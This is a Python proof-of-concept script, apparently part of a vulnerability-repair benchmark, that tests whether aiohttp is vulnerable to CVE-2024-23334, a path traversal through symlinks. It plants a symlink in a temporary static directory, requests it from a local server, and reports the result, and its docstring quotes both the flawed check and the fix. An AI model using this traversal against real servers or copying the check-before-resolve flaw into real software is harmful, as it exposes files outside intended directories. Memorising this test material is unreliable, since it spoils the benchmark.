#!/usr/bin/env python3
r"""PoC for CVE-2024-23334 — aiohttp path traversal via symlinks.

aiohttp < 3.9.3: when follow_symlinks=True, the path containment check
runs BEFORE symlink resolution.  A symlink inside the static directory that
points to a file outside can bypass the check.

Vulnerable code in web_urldispatcher.py (StaticResource.resolve):
    normalized_path = Path(os.path.normpath(unresolved_path))
    normalized_path.relative_to(self._directory)  # checks BEFORE resolve
    filepath = normalized_path.resolve()           # resolves symlink AFTER

Fix: check AFTER resolve:
    normalized_path = Path(os.path.normpath(unresolved_path))
    filepath = normalized_path.resolve()
    filepath.relative_to(self._directory)          # checks AFTER resolve

Exit 0 always; result communicated via JSON on stdout.
Outcome:
  "vulnerable" — symlink traversal succeeded (file outside static dir was served)
  "blocked"    — server rejected the request (correct behaviour)
"""
from __future__ import annotations

import asyncio
import importlib
import importlib.util
import json
import os
import pathlib
import sys
import tempfile

# Remove the repo root from sys.path so that 'import aiohttp' finds the
# system-installed package rather than the local stub directory.
_repo = os.path.realpath(os.environ.get("VULNREPAIR_REPO_PATH", os.getcwd()))
sys.path = [p for p in sys.path if p and os.path.realpath(p) != _repo]


def _emit(harness_ok: bool, outcome: str, detail: str = "") -> None:
    d: dict = {"schema_version": "1.0", "harness_ok": harness_ok, "outcome": outcome}
    if detail:
        d["detail"] = detail
    print(json.dumps(d))


def _patch_dispatcher() -> None:
    """Re-execute the (possibly patched) web_urldispatcher.py into the already-loaded
    module namespace.  This updates StaticResource/UrlDispatcher in place without
    triggering class-identity mismatches that reload() causes across submodules.
    """
    import aiohttp.web_urldispatcher as _mod  # ensure it is loaded first

    repo_path = os.environ.get("VULNREPAIR_REPO_PATH", os.getcwd())
    patch_file = os.path.join(repo_path, "aiohttp", "web_urldispatcher.py")

    with open(patch_file) as fh:
        code = compile(fh.read(), patch_file, "exec")
    exec(code, vars(_mod))  # noqa: S102 — intentional hot-patch for testing


async def _test(static_dir: pathlib.Path) -> str:
    """Start an aiohttp server and probe the symlink. Returns 'vulnerable' or 'blocked'."""
    import aiohttp
    from aiohttp import web

    app = web.Application()
    app.router.add_static("/static", static_dir, follow_symlinks=True)

    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "127.0.0.1", 0)
    await site.start()
    port = site._server.sockets[0].getsockname()[1]  # type: ignore[union-attr]

    result = "blocked"
    try:
        async with aiohttp.ClientSession() as session:
            url = f"http://127.0.0.1:{port}/static/escape_link"
            async with session.get(url) as resp:
                if resp.status == 200:
                    body = await resp.text()
                    if "TRAVERSAL_SECRET" in body:
                        result = "vulnerable"
    finally:
        await runner.cleanup()

    return result


def main() -> int:
    try:
        import aiohttp  # noqa: F401
    except ImportError as exc:
        _emit(False, f"import_error:{exc}")
        return 1

    try:
        _patch_dispatcher()
    except Exception as exc:
        _emit(False, f"patch_error:{type(exc).__name__}:{exc}")
        return 1

    with tempfile.TemporaryDirectory() as tmpdir:
        tmp = pathlib.Path(tmpdir)
        static_dir = tmp / "static"
        static_dir.mkdir()

        # Secret file OUTSIDE the static directory
        secret = tmp / "secret.txt"
        secret.write_text("TRAVERSAL_SECRET")

        # Symlink inside static_dir that points to the secret file outside
        (static_dir / "escape_link").symlink_to(secret)

        try:
            result = asyncio.run(_test(static_dir))
        except Exception as exc:
            _emit(False, f"runtime_error:{type(exc).__name__}:{exc}")
            return 1

    if result == "vulnerable":
        _emit(True, "vulnerable", "symlink inside static dir leaked file outside static directory")
    else:
        _emit(True, "blocked", "symlink traversal blocked — path outside static dir was rejected")

    return 0


if __name__ == "__main__":
    sys.exit(main())
